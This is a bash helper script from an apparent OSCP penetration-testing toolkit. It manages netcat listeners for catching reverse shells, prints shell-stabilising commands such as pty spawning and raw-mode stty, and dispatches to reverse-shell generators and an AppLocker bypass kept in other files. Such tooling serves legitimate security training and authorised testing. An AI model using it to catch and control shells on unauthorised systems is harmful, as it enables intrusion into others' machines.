#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
# shellcheck source=~/oscp/scripts/common/general.sh
source $SCRIPTDIR/general.sh
# shellcheck source=~/oscp/scripts/common/network.sh
source $SCRIPTDIR/network.sh
# shellcheck source=~/oscp/scripts/common/encoding_utils.sh
source $SCRIPTDIR/encoding_utils.sh
# shellcheck source=~/oscp/scripts/common/reverse_shell_windows.sh
source $SCRIPTDIR/reverse_shell_windows.sh
# shellcheck source=~/oscp/scripts/common/reverse_shell_windows_shellcode.sh
source $SCRIPTDIR/reverse_shell_windows_shellcode.sh
# shellcheck source=~/oscp/scripts/common/applocker_bypass.sh
source $SCRIPTDIR/applocker_bypass.sh
# shellcheck source=~/oscp/scripts/common/reverse_shell_linux.sh    
source $SCRIPTDIR/reverse_shell_linux.sh
# shellcheck source=~/oscp/scripts/common/reverse_shell_linux_shellcode.sh
source $SCRIPTDIR/reverse_shell_linux_shellcode.sh


start_listener() {
    if [ -z "$host_port" ]; then
        host_port=4444  # Default reverse shell port
    fi
    if [ -z "$log_dir" ]; then
        log_dir="./log"
    fi
    local stty_size=$(stty size)
    local terminal_type=$(echo $TERM)
    local stty_rows=$(echo "$stty_size" | awk '{print $1}')
    local stty_columns=$(echo "$stty_size" | awk '{print $2}')
    echo "stty rows: $stty_rows, columns: $stty_columns"
    echo "terminal type: $terminal_type"
    echo "Starting listener on port $host_port..."
    echo "/bin/sh -i"
    echo "/usr/bin/script -qc /bin/bash /dev/null"
    echo "exec busybox ash -i"
    echo "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'"
    echo "python3 -c 'import pty; pty.spawn(\"/bin/sh\")'"
    echo "Ctrl-Z"
    echo "stty -a"
    echo "stty raw -echo; fg"
    echo "export TERM=$terminal_type; export SHELL=bash; stty rows $stty_rows columns $stty_columns; reset"
    echo "export TERM=$terminal_type; export SHELL=sh; stty rows $stty_rows columns $stty_columns; reset"
    echo "export TERM=$terminal_type; export SHELL=ash; stty rows $stty_rows columns $stty_columns; reset"
    netcat_options="-k -l -v -n -p $host_port"
    echo "Netcat options: $netcat_options"
    # for interactive
    if [ ! -z "$interactive_shell" ]; then
        stty raw -echo; (stty size; cat) | nc $netcat_options 2>&1 | tee >(remove_color_to_log >> "$log_dir/listener_$host_port.log")
    else
        nc $netcat_options 2>&1 | tee >(remove_color_to_log >> "$log_dir/listener_$host_port.log")
    fi
}

is_listener_running() {
    if [ ! -z "$1" ]; then
        host_port=$1
    fi
    if [ -z "$host_port" ]; then
        host_port=4444  # Default reverse shell port
    fi
    running=$(pgrep -f "nc -k -l -v -n -p $host_port")
    if [[ $running ]]; then
        echo "Listener is running on port $host_port."
        return 0
    else
        running=$(pgrep -f "msfconsole.*LPORT $host_port")
        if [[ $running ]]; then
            echo "Listener is running on port $host_port."
            return 0
        fi
        echo "No listener is running on port $host_port."
        return 1
    fi
}

find_ready_listener_port() {
    local start_port=4444
    while is_listener_running $start_port > /dev/null; do
        #echo "Port $start_port is already in use. Trying next port..."
        start_port=$((start_port + 1))
    done
    echo "$start_port"
}

stop_listener() {
    local listener_pid=$(pgrep -f "nc -k -l -v -n -p $host_port")
    if [[ $listener_pid ]]; then
        kill -9 $listener_pid
        echo "Listener on port $host_port stopped."
    else
        echo "No listener found on port $host_port."
    fi
  
}

get_listener_command() {
    if [[ ! -z "$1" ]]; then
        host_port=$1
    fi
    local interactive=""
    if [[ ! -z "$2" ]]; then
        interactive=$2
    fi
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    echo $COMMONDIR/start_listener.sh "$project" "$host_port" "$interactive"
}

is_listener_connected() {
    local target_ip=""
    if [[ -z $1 ]]; then
        echo "The target_ip not specified, using the default $ip"        
        target_ip=$ip
    else
        target_ip=$1
    fi
    if ! is_listener_running; then
        echo "Listener is not running."
        exit 1
    fi
    if [[ ! -z $pivot_connected_ip ]]; then
        echo "Using pivot connected IP: $pivot_connected_ip"
        target_ip=$pivot_connected_ip
    fi
    if ss -tpn | grep ":$host_port .*$target_ip"; then
        echo "Listener is connected to $target_ip on port $host_port."
        return 0
    else
        echo "Listener is not connected to $target_ip on port $host_port."
        return 1
    fi
}

if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then

    if [[ "$1" == "get_bash_reverse_shell" ]]; then
        get_bash_reverse_shell "$2"
    elif [[ "$1" == "get_powershell_reverse_shell" ]]; then
        get_powershell_reverse_shell "$2" "$3"
    elif [[ "$1" == "get_powershell_reverse_shell_cmd" ]]; then
        get_powershell_reverse_shell_cmd "$2" "$3"
    elif [[ "$1" == "get_powershell_interactive_shell" ]]; then
        get_powershell_interactive_shell "$2" "$3"
    elif [[ "$1" == "get_windows_binaries_powershell" ]]; then
        get_windows_binaries_powershell "$2"
    elif [[ "$1" == "get_nc_reverse_shell_powershell" ]]; then
        get_nc_reverse_shell_powershell
    elif [[ "$1" == "start_listener" ]]; then
        start_listener
    elif [[ "$1" == "is_listener_running" ]]; then
        is_listener_running "$2"
    elif [[ "$1" == "find_ready_listener_port" ]]; then
        find_ready_listener_port
    elif [[ "$1" == "stop_listener" ]]; then
        stop_listener
    else
        echo "Unknown command: $1"
        exit 1
    fi
fi